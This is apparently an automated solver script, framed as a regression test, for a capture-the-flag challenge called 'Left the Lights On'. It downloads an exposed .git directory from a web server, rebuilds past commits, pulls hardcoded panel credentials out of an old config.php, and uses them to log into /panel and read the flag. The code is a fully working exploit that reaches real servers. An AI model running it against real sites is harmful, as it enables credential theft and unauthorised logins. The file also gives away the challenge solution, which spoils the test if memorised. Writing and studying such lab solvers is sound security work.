#!/usr/bin/env python3
"""
E2 "Left the Lights On" — automated solver (regression test).

Intended path, fully automated (no git-dumper needed — we reconstruct by hand):
  1. the site serves its .git directory (misconfiguration);
  2. read .git history: an early commit hardcoded the panel credentials, a later commit
     "removed" them — but the deployment still trusts them;
  3. recover those credentials from the historical commit;
  4. log into /panel with them and read the flag.

Standard library only. Usage: python solve.py [base_url]   (default http://localhost:8080)
"""
import re
import sys
import urllib.parse
import urllib.request
import zlib

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080").rstrip("/")
FLAG_RE = re.compile(r"DataCity\{[0-9A-Za-z_]+\}")
SHA_RE = re.compile(rb"\b[0-9a-f]{40}\b")
USER_RE = re.compile(r"\$panel_user\s*=\s*'([^']+)'")
PASS_RE = re.compile(r"\$panel_pass\s*=\s*'([^']+)'")


def get(path):
    with urllib.request.urlopen(BASE + path, timeout=15) as r:
        return r.read()


def obj(sha):
    """Fetch and inflate a loose git object; return (type, body)."""
    raw = get(f"/.git/objects/{sha[:2]}/{sha[2:]}")
    data = zlib.decompress(raw)
    hdr, _, body = data.partition(b"\x00")
    typ = hdr.split(b" ", 1)[0].decode()
    return typ, body


def tree_entries(body):
    """Parse a git tree object -> {name: hexsha}."""
    out, i = {}, 0
    while i < len(body):
        sp = body.index(b" ", i)
        nul = body.index(b"\x00", sp)
        name = body[sp + 1:nul].decode("utf-8", "replace")
        sha = body[nul + 1:nul + 21].hex()
        out[name] = sha
        i = nul + 21
    return out


def commit_shas():
    """Every commit the branch ever pointed at, via the reflog."""
    seen, order = set(), []
    for blob in (b"/.git/logs/HEAD", b"/.git/logs/refs/heads/main", b"/.git/logs/refs/heads/master"):
        try:
            data = get(blob.decode())
        except Exception:
            continue
        for m in SHA_RE.finditer(data):
            s = m.group(0).decode()
            if s != "0" * 40 and s not in seen:
                seen.add(s); order.append(s)
    return order


def main():
    print(f"[*] target: {BASE}")
    print(f"[*] confirming exposed .git: /.git/HEAD -> {get('/.git/HEAD').strip().decode()!r}")

    creds = None
    for sha in commit_shas():
        typ, body = obj(sha)
        if typ != "commit":
            continue
        tree = re.search(rb"^tree ([0-9a-f]{40})", body, re.M)
        if not tree:
            continue
        _, tbody = obj(tree.group(1).decode())
        entries = tree_entries(tbody)
        if "config.php" not in entries:
            continue
        _, cfg = obj(entries["config.php"])
        text = cfg.decode("utf-8", "replace")
        u, p = USER_RE.search(text), PASS_RE.search(text)
        if u and p:
            creds = (u.group(1), p.group(1))
            print(f"[+] found hardcoded credentials in commit {sha[:10]}: {creds[0]} / {creds[1]}")
            break

    if not creds:
        raise SystemExit("[!] no hardcoded credentials found in .git history")

    data = urllib.parse.urlencode({"username": creds[0], "password": creds[1]}).encode()
    with urllib.request.urlopen(urllib.request.Request(BASE + "/panel", data=data), timeout=15) as r:
        html = r.read().decode("utf-8", "replace")
    m = FLAG_RE.search(html)
    if not m:
        raise SystemExit("[!] logged into /panel but no flag found")
    print(f"[+] FLAG: {m.group(0)}")


if __name__ == "__main__":
    main()
